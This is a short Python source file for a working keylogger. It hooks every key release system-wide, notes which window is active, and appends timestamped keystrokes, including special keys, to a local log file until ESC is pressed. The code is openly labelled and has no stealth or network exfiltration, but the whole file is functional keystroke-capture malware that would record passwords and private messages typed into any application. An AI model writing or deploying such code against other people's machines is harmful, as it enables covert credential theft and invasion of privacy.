import keyboard
from datetime import datetime
import pygetwindow as gw


LOG_FILE = "log.txt"

last_window = None


def getActiveWindow():
    try:
        return gw.getActiveWindow().title
    except Exception:
        return "Unknown Window"

def writeToFile(key,timestamp):
    with open (LOG_FILE,"a")as file:
        file.write(f"{timestamp}- {key}\n")
    

def onKeyPress(event):
    key= event.name
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S ")
    global last_window
    
    active_window = getActiveWindow()
    
    if active_window != last_window:
        writeToFile(f"\nActive Windows : {active_window}",timestamp)
        last_window = active_window
    
    if len(key)>1:
        if key == "space":
            key = " "
        elif key == "enter":
            key = "\n[Enter]\n"
        elif key == "backspace":
            key = "[BACKSPACE]"
        elif key == "ctrl":
            key = "[CTRL]"
        else:
            key = f"[{key.upper()}]"
    writeToFile(key,timestamp)
    
def startKeylogger():
    print("Keylogger is Running...(Press ESC to stop)")
    keyboard.on_release(callback=onKeyPress)
    keyboard.wait("esc")
    print("Keylogger is stoped")
    
if __name__ == "__main__":
    startKeylogger()